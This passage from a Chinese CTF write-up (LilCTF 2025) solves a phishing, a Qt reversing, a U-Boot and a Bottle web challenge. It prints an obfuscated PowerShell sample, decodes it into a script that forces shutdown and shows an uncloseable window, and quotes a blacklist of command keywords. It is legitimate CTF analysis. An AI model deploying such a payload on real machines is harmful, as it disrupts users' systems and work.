z$o+$g$i$e+$g$b$u$o+$g$b$u$d+$g$b$b$x+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$o$u+$g$z$o+$g$x$e+$g$b$b$b+$g$b$b$u+$g$b$b$d+$g$b$b$b+$g$b$u$i+$g$l$e+$g$b$b$d+$g$z$o+$g$o$o+$g$z$q+$g$d$o+$g$d$q+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$x+$g$i$o+$g$b$u$b+$g$b$q$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$z$x$i$q$d+$g$z$e$z$q$o+$g$q$e$i$u$l+$g$q$x$z$e$e+$g$z$q+$g$b$u$q+$g$b$u$i+$g$l$e+$g$b$u$z+$g$x$d$z$u$e+$g$z$x$i$q$d+$g$q$u$u$b$u+$g$z$b$z$i$z+$g$q$b$o$e$d+$g$q$x$b$d$l+$g$q$o$d$l$u+$g$q$u$u$o$u+$g$q$u$l$i$x+$g$q$l$x$b$x+$g$z$u$z$o$u+$g$q$b$x$u$q+$g$x$d$q$l$q+$g$b$u$q+$g$b$u$i+$g$l$e+$g$b$u$z+$g$z$q+$g$q$z$x$u$b+$g$q$q$z$b$q+$g$z$e$u$q$e+$g$z$e$z$q$o+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$x+$g$e$x+$g$b$b$b+$g$l$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$u+$g$b$b$b+$g$b$u$d+$g$b$b$u+$g$b$b$x+$g$o$u+$g$d$o+$g$d$q+$g$o$o+$g$z$q+$g$d$u+$g$d$q+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$x+$g$x$d+$g$b$b$e+$g$b$b$x+$g$b$b$b+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$b+$g$x$e+$g$b$b$b+$g$b$u$i+$g$b$b$b+$g$b$b$o+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$i$e+$g$b$u$o+$g$b$u$d+$g$b$b$x+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$o$u+$g$z$o+$g$q$o$o$l$o+$g$z$x$e$b$l+$g$z$i$d$l$e+$g$o$u$x$d$e+$g$z$o+$g$o$o+$g$z$q+$g$o$l+$g$d$o+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$x+$g$i$o+$g$b$u$b+$g$b$q$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$q$u$z$q$u+$g$z$u$z$o$u+$g$z$u$u$u$d+$g$z$z$u$o$b+$g$q$z$d$d$i+$g$q$q$z$b$q+$g$z$q+$g$o$l+$g$o$i+$g$z$q+$g$q$u$l$l$i+$g$z$i$u$o$e+$g$q$b$d$b$i+$g$q$u$i$d$b+$g$q$x$o$q$x+$g$x$d$q$l$q+$g$z$d$i$z$b+$g$q$u$o$o$d+$g$q$z$z$i$o+$g$q$u$z$q$u+$g$z$u$z$o$u+$g$q$o$u$z$e+$g$q$u$z$b$x+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$x+$g$e$x+$g$b$b$b+$g$l$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$i$u+$g$b$b$b+$g$b$u$d+$g$b$b$u+$g$b$b$x+$g$o$u+$g$d$o+$g$d$q+$g$o$o+$g$z$q+$g$d$b+$g$o$i+$g$o$i+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$x+$g$x$d+$g$b$b$e+$g$b$b$x+$g$b$b$b+$g$i$z+$g$b$u$d+$g$b$q$q+$g$b$u$b+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$b+$g$x$e+$g$b$b$b+$g$b$u$i+$g$b$b$b+$g$b$b$o+$g$z$q+$g$x$b+$g$z$q+$g$z$o+$g$i$e+$g$b$u$o+$g$b$u$d+$g$b$b$x+$g$b$u$b+$g$z$o+$g$b$z+$g$b$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$z$q+$g$x$b+$g$z$q+$g$e$i+$g$b$u$b+$g$b$b$l+$g$o$d+$g$e$l+$g$l$i+$g$b$u$x+$g$b$u$b+$g$l$l+$g$b$b$x+$g$z$q+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$x$i+$g$b$b$o+$g$l$e+$g$b$b$l+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$o$u+$g$z$o+$g$q$o$o$l$o+$g$z$x$e$b$l+$g$z$i$d$l$e+$g$o$u$x$d$e+$g$z$o+$g$o$o+$g$z$q+$g$o$l+$g$d$o+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$e+$g$b$b$b+$g$b$b$u+$g$b$b$x+$g$b$b$o+$g$b$b$b+$g$b$u$i+$g$b$b$d+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$i$q+$g$l$e+$g$b$b$u+$g$b$u$z+$g$b$u$b+$g$o$u+$g$x$o+$g$o$u+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$o$l+$g$o$o+$g$z$q+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$u+$g$o$o+$g$z$q+$g$z$x+$g$e$x+$g$l$e+$g$l$i+$g$b$u$b+$g$b$u$i+$g$d$b+$g$o$b+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$l$d+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$b$b$u+$g$o$u+$g$b$q$z+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$l$l+$g$b$b$x+$g$b$u$d+$g$b$b$i+$g$l$e+$g$b$b$x+$g$b$u$b+$g$o$u+$g$o$b+$g$b$q$d+$g$o$b+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$x$d+$g$b$u$u+$g$b$u$u+$g$l$d+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$x$e+$g$b$u$i+$g$b$b$b+$g$b$b$d+$g$b$u$d+$g$b$b$u+$g$b$u$z+$g$o$u+$g$b$q$z+$g$b$z+$g$b$u+$g$z$q+$g$z$q+$g$z$q+$g$z$q+$g$z$x+$g$l$d+$g$o$x+$g$x$e+$g$l$e+$g$b$b$u+$g$l$l+$g$b$u$b+$g$b$u$i+$g$z$q+$g$x$b+$g$z$q+$g$z$x+$g$i$o+$g$b$b$o+$g$b$b$e+$g$b$u$b+$g$b$z+$g$b$u+$g$z$q+$g$z$q+$g$z$q+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$l$z+$g$d$i+$g$d$i+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$o$u+$g$z$o+$g$b$l$l$i$b+$g$q$u$i$u$b+$g$z$d$e$x$i+$g$q$u$i$d$b+$g$z$i$z$i$b+$g$x$d$q$i$b+$g$z$o+$g$o$o+$g$z$q+$g$z$o+$g$q$d$d$d$q+$g$z$b$u$z$o+$g$z$o+$g$o$o+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$e$z+$g$l$l+$g$b$b$b+$g$b$b$u+$g$l$z+$g$d$i+$g$d$i+$g$e$l+$g$e$d+$g$o$o+$g$z$q+$g$l$b+$g$i$z+$g$b$q$b+$g$b$b$d+$g$b$b$x+$g$b$u$b+$g$b$u$l+$g$o$x+$g$i$e+$g$b$u$d+$g$b$b$u+$g$b$u$u+$g$b$b$b+$g$b$b$l+$g$b$b$d+$g$o$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$b$b$d+$g$o$x+$g$e$e+$g$b$u$b+$g$b$b$d+$g$b$b$d+$g$l$e+$g$b$u$z+$g$b$u$b+$g$x$x+$g$b$b$b+$g$b$q$u+$g$e$z+$g$l$l+$g$b$b$b+$g$b$b$u+$g$l$z+$g$d$i+$g$d$i+$g$e$z+$g$b$b$u+$g$b$u$q+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$l$e+$g$b$b$x+$g$b$u$d+$g$b$b$b+$g$b$b$u+$g$o$b+$g$b$z+$g$b$u+$g$b$q$d+$g$o$b+$g$b$z+$g$b$u+$g$b$z+$g$b$u+$g$z$x+$g$e$u+$g$b$b$b+$g$b$b$o+$g$b$u$l+$g$o$x+$g$i$z+$g$b$u$o+$g$b$b$b+$g$b$b$l+$g$x$i+$g$b$u$d+$g$l$e+$g$b$u$i+$g$b$b$b+$g$b$u$z+$g$o$u+$g$o$b+$g$z$q+$g$b$q$o+$g$z$q+$g$e$l+$g$b$b$e+$g$b$b$x+$g$o$d+$g$e$i+$g$b$b$e+$g$b$u$i+$g$b$u$i"
12
13# 3. 按 `+` 号分割成块
14# 每个块的形式是 $g$ + 变量名 + 变量名 ...
15parts = payload.split('+')
16
17decoded_string = ""
18# 4. 循环处理每个块
19for part in parts:
20    # 使用正则表达式找到所有变量名 (单个字母)
21    var_names = re.findall(r'\$([a-z])', part)
22
23    number_str = ""
24    # 5. 将变量名替换为实际的数字字符串
25    for name in var_names:
26        if name in variables:
27            number_str += variables[name]
28
29    # 6. 将数字字符串转为整数，再通过chr()转为ASCII字符
30    if number_str:
31        ascii_code = int(number_str)
32        decoded_string += chr(ascii_code)
33
34# 7. 打印最终解密出的脚本
35print(decoded_string)
36
37# $DebugPreference = $ErrorActionPreference = $VerbosePreference = $WarningPreference = "SilentlyContinue"
38
39# [void] [System.Reflection.Assembly]::LoadWithPartialName("System.Windows.Forms")
40# [void] [System.Reflection.Assembly]::LoadWithPartialName("System.Drawing")
41
42# shutdown /s /t 600 >$Null 2>&1
43
44# $Form = New-Object System.Windows.Forms.Form
45# $Form.Text = "Ciallo～(∠·ω< )⌒★"
46# $Form.StartPosition = "Manual"
47# $Form.Location = New-Object System.Drawing.Point(40, 40)
48# $Form.Size = New-Object System.Drawing.Size(720, 480)
49# $Form.MinimalSize = New-Object System.Drawing.Size(720, 480)
50# $Form.MaximalSize = New-Object System.Drawing.Size(720, 480)
51# $Form.FormBorderStyle = "FixedDialog"
52# $Form.BackColor = "#0077CC"
53# $Form.MaximizeBox = $False
54# $Form.TopMost = $True
55
56
57# $fF1IA49G = "LILCTF{Be_vlgILant_AGalN5t_PHiSHlNG}"
58# $fF1IA49G = "N0pe"
59
60
61# $Label1 = New-Object System.Windows.Forms.Label
62# $Label1.Text = ":)"
63# $Label1.Location = New-Object System.Drawing.Point(64, 80)
64# $Label1.AutoSize = $True
65# $Label1.ForeColor = "White"
66# $Label1.Font = New-Object System.Drawing.Font("Consolas", 64)
67
68# $Label2 = New-Object System.Windows.Forms.Label
69# $Label2.Text = "这里没有 flag；这个窗口是怎么出现的呢，flag 就在那里"
70# $Label2.Location = New-Object System.Drawing.Point(64, 240)
71# $Label2.AutoSize = $True
72# $Label2.ForeColor = "White"
73# $Label2.Font = New-Object System.Drawing.Font("微软雅黑", 16)
74
75# $Label3 = New-Object System.Windows.Forms.Label
76# $Label3.Text = "你的电脑将在 10 分钟后关机，请保存你的工作"
77# $Label3.Location = New-Object System.Drawing.Point(64, 300)
78# $Label3.AutoSize = $True
79# $Label3.ForeColor = "White"
80# $Label3.Font = New-Object System.Drawing.Font("微软雅黑", 16)
81
82# $Form.Controls.AddRange(@($Label1, $Label2, $Label3))
83
84# $Form.Add_Shown({$Form.Activate()})
85# $Form.Add_FormClosing({
86#     $_.Cancel = $True
87#     [System.Windows.Forms.MessageBox]::Show("不允许关闭！", "提示", [System.Windows.Forms.MessageBoxIcon]::OK, [System.Windows.Forms.MessageBoxIcon]::Information)
88# })
89
90# $Form.ShowDialog() | Out-Null
```

在输出中找到 flag

flag

```
🚩LILCTF{Be_vlgILant_AGalN5t_PHiSHlNG}
```

## Qt_Creator

### Challenge

> **出题**：晓梦ovo
>
> **难度**：简单
>
> ---
>
> 立志成为软件开发糕手！诶？我注册码是多少来着
> ps : 本exe为安装包，请先安装程序再进行分析，注册码即为flag

### Solution

安装后在安装目录找到 `demo_code_editor.exe` 然后对其进行逆向

在程序入口点 WinMain 找到核心函数 `sub_4015E0`

![LilCTF2025-5](./images/05.webp)

分析 UI 初始化函数 `sub_403400`

![LilCTF2025-6](./images/06.webp)

程序调用 `sub_40EE30` 来创建一个对话框(QDialog)，并立即使用 exec() 以模态方式显示它

这意味着用户必须先处理这个对话框程序才能继续，因此这个对话框就是注册窗口，将焦点转向 `sub_40EE30`

![LilCTF2025-7](./images/07.webp)

c

```c
1int __thiscall sub_40EE30(_DWORD *this, int a2)
2{
3  // 1. 硬编码的字符串片段(密文)
4  this[7] = QString::fromAscii_helper((QString *)"KJKDS", (const char *)5);
5  this[8] = QString::fromAscii_helper((QString *)"GzR6`", (const char *)5);
6  this[9] = QString::fromAscii_helper((QString *)"bsd5s", (const char *)5);
7  this[10] = QString::fromAscii_helper((QString *)"1q`0t", (const char *)5);
8  this[11] = QString::fromAscii_helper((QString *)"^wdsx", (const char *)5);
9  this[12] = QString::fromAscii_helper((QString *)"`b1mw", (const char *)5);
10  this[13] = QString::fromAscii_helper((QString *)"2oh4mu|", (const char *)7);
11  // ... (通过 QString::append 拼接) ...
12
13  // 2. 创建UI控件
14  v40 = (QVBoxLayout *)operator new(0x18u);
15  QLineEdit::QLineEdit(*v19, v62); // 创建输入框
16  v19[5] = v40;
17  // ...
18  v46 = (QVBoxLayout *)operator new(0x18u);
19  QPushButton::QPushButton(*v19, (QWidget *)n2_1); // 创建按钮
20  // ...
21
22  // 3. 连接信号与槽
23  QMetaObject::connectSlotsByName((QMetaObject *)this, (QObject *)n2_2);
24}
```

得到密文 `KJKDSGzR6`bsd5s1q`0t^wdsx`b1mw2oh4mu|`

connectSlotsByName 最终会调用到属于我们这个对话框类（Register）的某个成员函数。这些成员函数（特别是槽函数）的地址通常都记录在类的虚函数表（vtable）中

我们回到 `sub_40EE30` 的汇编代码开头，找到了初始化虚函数表指针的关键指令：

![LilCTF2025-8](./images/08.webp)

asm

```asm
1.text:0040EE5B mov dword ptr [edi], offset off_42F394
```

这条指令告诉我们 `off_42F394` 就是该对话框类的虚函数表地址，双击 `off_42F394` 跳转到数据段，看到了一个由函数指针组成的列表

![LilCTF2025-9](./images/09.webp)

我们审查了虚函数表中的所有未命名函数，发现它们要么是析构函数 (sub_40FD00)，要么是处理原生窗口事件的函数 (sub_410520)，没有一个是符合我们预期的验证函数

这个发现一度让我们陷入困境，但它也带来了一个重要的结论：我们要找的槽函数不是一个虚函数，而是一个普通的成员函数。非虚成员函数不会出现在虚函数表中

那么一个非虚的槽函数是如何被信号触发的呢？答案就在 Qt 的核心机制——**元对象调用**中

当一个信号被触发时，Qt 的元对象系统会查找对应的槽，并通过一个名为 `qt_metacall` 的特殊成员函数来调用它。

幸运的是，`qt_metacall` 本身是一个虚函数，所以它一定在虚函数表里

我们在虚函数表中找到了 `sub_411430`，其内部逻辑和 `qt_metacall` 的标准实现完全吻合：

![LilCTF2025-10](./images/10.webp)

当有信号需要调用本类的槽函数时，程序会检查一个内部的方法索引 v3；当索引号为 0 或 1 时（对应 UI 上的两个按钮），程序会统一调用函数 `sub_4113A0`

`sub_4113A0` 的逻辑非常简单，它扮演了一个跳板的角色：

![LilCTF2025-11](./images/11.webp)

通过简单推断我们可以确定 `sub_410100` 就是验证函数：

![LilCTF2025-12](./images/12.webp)

c

```c
1int __fastcall sub_410100(_DWORD *a1)
2{
3  // ...
4  sub_40FFF0(a1, &v22); // 对拼接后的硬编码字符串进行变换
5  QLineEdit::text(...); // 获取用户输入
6  v20 = operator==(&v21); // 比较用户输入和变换后的字符串
7  // ...
8  if (!v20) {
9    QMessageBox::warning(...); // 失败
10    exit(0);
11  } else {
12    QMessageBox::information(...); // 成功
13  }
14}
```

程序将用户输入的内容与一个“正确答案”进行比较，而这个“正确答案”是通过调用 `sub_40FFF0` 函数对之前拼接好的硬编码字符串进行变换（加密）后得到的，因此 flag 就是 `sub_40FFF0` 函数的输出结果

最后我们分析加密函数 `sub_40FFF0`：

![LilCTF2025-13](./images/13.webp)

函数实现了一个简单的替换加密算法：遍历输入字符串，将偶数位索引的字符ASCII码加1，奇数位索引的字符ASCII码减1

python

```python
1cipher = "KJKDSGzR6`bsd5s1q`0t^wdsx`b1mw2oh4mu|"
2plain = ""
3for i, char in enumerate(cipher):
4    plain += chr(ord(char) + 1) if i % 2 == 0 else chr(ord(char) - 1)
5print(plain)
```

flag

```
🚩LILCTF{Q7_cre4t0r_1s_very_c0nv3ni3nt}
```

## Oh_My_Uboot

### Challenge

> **出题**：PangBai
>
> **难度**：中等
>
> ---
>
> Do you like uboot?

### Solution

先把字符串全部丢给AI问问看有没有疑似密文的

![LilCTF2025-14](./images/14.webp)

然后发现了这一条：

text

```
1rodata:60875CB3 5W2b9PbLE6SIc3WP=X6VbPI0?X@HMEWH;
```

跳转到地址 0x60875CB3，然后对这个地址查找交叉引用

![LilCTF2025-15](./images/15.webp)

发现函数 `sub_60813F74` 引用了地址 0x60875CB3，跳转过去看看

![LilCTF2025-16](./images/16.webp)

找到加密函数 `sub_60813E3C`

![LilCTF2025-17](./images/17.webp)

这个函数对输入明文进行 XOR 0x72，接着将XOR后的结果视为一个大整数，并将其转换为Base58编码

不过这里的字符集是自定义的：

text

```
10123456789:;<=>?@ABCDEFGHIJKLMNOPQRSTUVWXYZ[\]^_`abcdefghi
```

然后用厨子解就行[From Base58, XOR - CyberChef](https://gchq.github.io/CyberChef/#recipe=From_Base58('0123456789:;%3C%3D%3E?@ABCDEFGHIJKLMNOPQRSTUVWXYZ%5B%5C%5D%5E_%60abcdefghi',true)XOR(%7B'option':'Hex','string':'72'%7D,'Standard',false)&input=NVcyYjlQYkxFNlNJYzNXUD1YNlZiUEkwP1hASE1FV0g7)

![LilCTF2025-18](./images/18.webp)

flag

```
🚩LILCTF{Ub007_1s_v3ry_ez}
```

# web

## ez_bottle

### Challenge

> **出题**：0raN9e
>
> **难度**：简单
>
> ---
>
> 能顺利帮瓶子回去嘛

### Solution

这题的解法有点难绷，并非什么正经的解法

一开始是 2群 有一位师傅提到了 bing 上面搜到了答案，因此尝试搜索代码中最具有特色的黑名单 `["{", "}", "os", "eval", "exec", "sock", "<", ">", "bul", "class", "?", ":", "bash", "_", "globals", "get", "open"]`

![LilCTF2025-19](./images/19.webp)

一搜就发现了这个[Chat01](https://chat01.ai/zh/chat/01K2NWD7Q8KZKCMKNNTWW2FGQE)（搜索引擎的爬虫有点离谱了）

跟着里面的记录做就解出来了

![LilCTF2025-20](./images/20.webp)

flag

```
🚩LILCTF{bO77l3_hA$_8eEN_ReCycLed}
```
